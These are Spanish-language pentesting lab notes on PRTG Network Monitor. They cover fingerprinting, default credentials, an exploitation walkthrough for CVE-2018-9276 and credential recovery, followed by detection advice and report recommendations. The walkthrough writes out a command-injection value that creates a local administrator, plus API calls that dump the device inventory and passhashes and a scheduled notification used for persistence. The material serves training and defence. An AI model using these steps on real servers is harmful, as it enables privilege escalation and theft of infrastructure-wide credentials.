---
tags:
  - Web/Red-Team
  - PRTG
  - Pentesting/Explotacion
Descripción: "Monitorización agentless que corre como SYSTEM y guarda credenciales privilegiadas de cada dispositivo: el almacén importa más que el RCE"
Fecha de actualización: 2026-12-14
Nota previa: "[[03 - Arsenal de herramientas para Splunk]]"
Nota siguiente: "[[00 - Enumeración y ataques a osTicket]]"
Area: "[[Common Applications.base|Common Applications]]"
---

<mark style="background: #ADCCFFA6;">PRTG Network Monitor (Paessler) es un sistema de monitorización de red *agentless*</mark>, en Delphi, con interfaz web en el **puerto 8080**. Corre como `SYSTEM` en Windows → un RCE aquí es un foothold privilegiado. Aparece sobre todo en interno (la box **Netmon** de HTB lo ilustra).

# Fingerprinting

`nmap -sV` da la firma inconfundible, y el `prtgversion` está en el HTML de login:

```shell-session
$ sudo nmap -sV -p8080 10.129.201.50
8080/tcp  open  http  Indy httpd 17.3.33.2830 (Paessler PRTG bandwidth monitor)

$ curl -s http://10.129.201.50:8080/index.htm | grep prtgversion
... prtgmini.css?prtgversion=17.3.33.2830 ...
```

<mark style="background: #FFB86CA6;">Credenciales por defecto `prtgadmin:prtgadmin`</mark> (EyeWitness las pre-rellena; a menudo sin cambiar — en el lab, `prtgadmin:Password123`).

# CVE-2018-9276 — command injection autenticada

En PRTG < 18.2.39, <mark style="background: #FF5582A6;">el campo *Parameter* de una **Notification** se pasa directo a un script PowerShell sin sanitizar</mark>. Flujo con acceso admin:

1. **Setup → Account Settings → Notifications → Add new notification**.
2. Marcar **EXECUTE PROGRAM** → *Program File*: `Demo exe notification - outfile.ps1`.
3. En *Parameter*, inyectar el comando (aquí, crear un admin local):
   ```text
   test.txt;net user prtgadm1 Pwn3d_by_PRTG! /add;net localgroup administrators prtgadm1 /add
   ```
4. **Save** → **Test** (la notificación se encola y ejecuta).

Es **command injection ciega** (no hay salida). Se verifica el resultado — p. ej. confirmar el admin local con **NetExec** (`nxc`; sucesor de CrackMapExec, que quedó archivado en dic-2023 por un fork hostil — misma sintaxis):

```shell-session
$ nxc smb 10.129.201.50 -u prtgadm1 -p Pwn3d_by_PRTG!
SMB  10.129.201.50  445  APP03  [+] APP03\prtgadm1:Pwn3d_by_PRTG! (Pwn3d!)
```

Desde ahí, `evil-winrm`, `wmiexec.py`/`psexec.py` (impacket) o RDP.

> [!info]+ Detalle útil: persistencia
> La notificación se puede **programar** para ejecutarse a una hora fija cada día → mecanismo de persistencia sencillo en compromisos largos. Modernización: PRTG sigue en interno; CVE-2018-9276 se explota aún en versiones sin parchear. Herramientas: `prtg-exploit.sh`, módulos de Metasploit, `nuclei -tags prtg`. El primer test, siempre `prtgadmin:prtgadmin`.

# Lo que contiene: el almacén de credenciales

Antes que el RCE, lo que de verdad justifica el esfuerzo. PRTG es *agentless*, y eso significa que <mark style="background: #FFB86CA6;">tiene credenciales guardadas para cada dispositivo que monitoriza</mark>: SNMP, WMI, SSH, VMware, bases de datos. Es el mismo razonamiento que con [[01 - Observabilidad - Grafana, Kibana, Zabbix y Nagios|Grafana y Zabbix]], con el agravante de que aquí las credenciales son de administración, no de lectura: para consultar WMI en un Windows hace falta una cuenta privilegiada en ese host.

```shell-session
# La API acepta la contraseña o el passhash y devuelve JSON
$ curl -s "http://10.129.201.50:8080/api/table.json?content=devices&columns=device,host,group&username=prtgadmin&password=Password123"
$ curl -s "http://10.129.201.50:8080/api/table.json?content=sensors&columns=device,sensor,status&count=500&username=...&password=..."

# El passhash: equivalente a la contraseña para la API
$ curl -s "http://10.129.201.50:8080/api/getpasshash.htm?username=prtgadmin&password=Password123"
```

| Fichero | Qué contiene |
| - | - |
| `PRTG Configuration.dat` | <mark style="background: #FF5582A6;">La configuración completa, con las credenciales de todos los dispositivos</mark> |
| `PRTG Configuration.old` y `.old.bak` | Copias de seguridad automáticas, a menudo olvidadas y con credenciales antiguas |
| `PRTG Graph Data Cache.dat` | Datos históricos |

Están en `C:\ProgramData\Paessler\PRTG Network Monitor\`. <mark style="background: #8000E1A6;">Las contraseñas del `.dat` están ofuscadas, no cifradas</mark>: el algoritmo es conocido y reversible sin clave, lo que convierte la lectura del fichero en recuperación de credenciales en claro. El `.old` es el detalle que más veces ha dado el resultado, porque sobrevive a los cambios de contraseña recientes.

> [!important]+
> La consecuencia para el alcance: <mark style="background: #FFB8EBA6;">un PRTG comprometido no es un host, es un conjunto de cuentas privilegiadas sobre toda la infraestructura monitorizada</mark>. En un informe, eso se reporta como tal — el hallazgo no es "RCE en PRTG", es "credenciales de administración de N sistemas recuperables desde el servidor de monitorización".

# Telemetría

PRTG mantiene un **registro de auditoría propio** (*Logs → System Events*) y un historial de objetos que registra quién cambió qué y cuándo. Lo relevante por acción:

| Acción | Qué queda |
| - | - |
| Login y fallo de login | Entrada en el log del sistema, con usuario e IP |
| **Crear o modificar una notificación** | <mark style="background: #FF5582A6;">Entrada explícita en el historial del objeto, con el usuario</mark> |
| Disparar una notificación de prueba | Entrada en el log, con su resultado |
| Consultas a la API | Log del servidor web interno (Indy httpd) |
| Lectura del fichero de configuración | Nada, salvo que haya auditoría de ficheros de Windows |

<mark style="background: #8000E1A6;">Crear una notificación con un *Program File* es, por tanto, una de las acciones más visibles que se pueden hacer en PRTG</mark>, y queda atribuida. La notificación programada para ejecutarse cada día es más discreta en el momento pero deja un objeto permanente en la configuración que cualquier revisión encuentra — y que hay que **eliminar explícitamente** al cerrar el engagement, documentándolo.

La señal de segundo orden, que es la que un SOC debería tener: el proceso `PRTG Server.exe` lanzando `powershell.exe` o `cmd.exe`. Ocurre de forma legítima cuando hay notificaciones de tipo programa configuradas, así que la detección útil es por **línea de comandos anómala**, no por la relación padre-hijo.

# Arsenal

| Herramienta | Para qué |
| - | - |
| `nmap -sV -p8080` | Fingerprint y versión: la firma `Indy httpd ... (Paessler PRTG...)` es inequívoca |
| `curl` sobre `/api/table.json` | <mark style="background: #ADCCFFA6;">El inventario completo de dispositivos y sensores</mark>, que es el objetivo |
| `nuclei -tags prtg` | CVEs conocidas y la detección del panel |
| [`nxc`](https://github.com/Pennyw0rth/NetExec) | Verificar credenciales obtenidas contra SMB, WinRM y el resto |
| `evil-winrm`, `impacket` | Post-explotación una vez hay cuenta válida |

```shell-session
$ nmap -sV -p8080 --script=http-title 10.129.201.50
$ nuclei -u http://10.129.201.50:8080 -tags prtg -severity medium,high,critical
$ nxc smb 10.129.201.0/24 -u usuario -p 'contraseña' --shares
```

> [!important]+ Para el informe
> 1. **Cambiar `prtgadmin:prtgadmin`** y no exponer el 8080.
> 2. **Cuentas de monitorización con el mínimo privilegio**, no administradores de dominio. Es la recomendación de más impacto y la que casi nunca se aplica, porque WMI "necesita" privilegios y nadie acota cuáles.
> 3. **Proteger `C:\ProgramData\Paessler\`** con ACL restrictiva y auditoría de acceso a ficheros, incluidos los `.old`.
> 4. **Alerta por creación de notificaciones de tipo *Execute Program***, que es el vector y queda registrado.

Siguiente, un sistema de ticketing donde el ataque es de funcionalidad: [[00 - Enumeración y ataques a osTicket|osTicket]].

> [!info]+ Fuentes
> - [Paessler — PRTG API](https://www.paessler.com/manuals/prtg/application_programming_interface_api_definition) (`/api/table.json`, `getpasshash.htm` y el uso del *passhash* en lugar de la contraseña) · [Data storage](https://www.paessler.com/manuals/prtg/data_storage), que documenta la ubicación de `PRTG Configuration.dat` y sus copias · [Logs y auditoría](https://www.paessler.com/manuals/prtg/logs).
> - [CVE-2018-9276](https://nvd.nist.gov/vuln/detail/CVE-2018-9276) y el [aviso de Paessler](https://kb.paessler.com/en/topic/80168), con la corrección en 18.2.39.
> - [NetExec](https://github.com/Pennyw0rth/NetExec), sucesor mantenido de CrackMapExec.
> - Consultado 2026-12-14.
